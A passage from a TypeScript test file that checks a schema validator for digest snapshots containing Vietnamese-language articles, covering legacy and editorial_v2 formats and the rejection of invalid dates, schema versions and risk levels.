  it('accepts legacy and editorial_v2 articles side by side in one snapshot', () => {
    const legacy = makeCard({
      full_name: 'acme/legacy',
      owner: 'acme',
      name: 'legacy',
      article: {
        markdown_vi: 'Bài viết tiếng Việt kiểu cũ.',
      },
    });
    const modern = makeCard({
      full_name: 'acme/modern',
      owner: 'acme',
      name: 'modern',
      article: {
        markdown_vi: 'Bài viết tiếng Việt kiểu mới.',
        editorial_v2: makeEditorial(),
      },
    });

    const parsed = PublicDigestSnapshotSchema.parse(
      makeSnapshot([legacy, modern], { top10_goodailist: [modern] }),
    );

    expect(parsed.watchlist_items[0]!.article!.editorial_v2).toBeUndefined();
    expect(parsed.watchlist_items[1]!.article!.editorial_v2).toBeDefined();
    expect(parsed.watchlist_items[1]!.article!.editorial_v2!.tieu_de).toBe(
      'Công cụ MCP gọn nhẹ cho Antigravity',
    );
    expect(parsed.top10_goodailist[0]!.article!.editorial_v2).toBeDefined();
  });

  it('accepts a snapshot with no articles at all', () => {
    const parsed = PublicDigestSnapshotSchema.parse(makeSnapshot([]));
    expect(parsed.watchlist_items).toEqual([]);
    expect(parsed.schema_version).toBe(1);
  });

  it('rejects snapshots with an invalid edition date or schema version', () => {
    expect(
      PublicDigestSnapshotSchema.safeParse(makeSnapshot([], { edition_date: '05-01-2026' })).success,
    ).toBe(false);
    expect(
      PublicDigestSnapshotSchema.safeParse(makeSnapshot([], { schema_version: 2 as never })).success,
    ).toBe(false);
  });

  it('rejects an editorial_v2 payload that violates the shared schema', () => {
    const bad = makeCard({
      article: {
        markdown_vi: 'x',
        editorial_v2: { ...makeEditorial(), rui_ro: [{ muc: 'cuc-cao', ten: 'a', tom_tat: 'b', chi_tiet: 'c' }] } as never,
      },
    });

    expect(PublicDigestSnapshotSchema.safeParse(makeSnapshot([bad])).success).toBe(false);
  });
});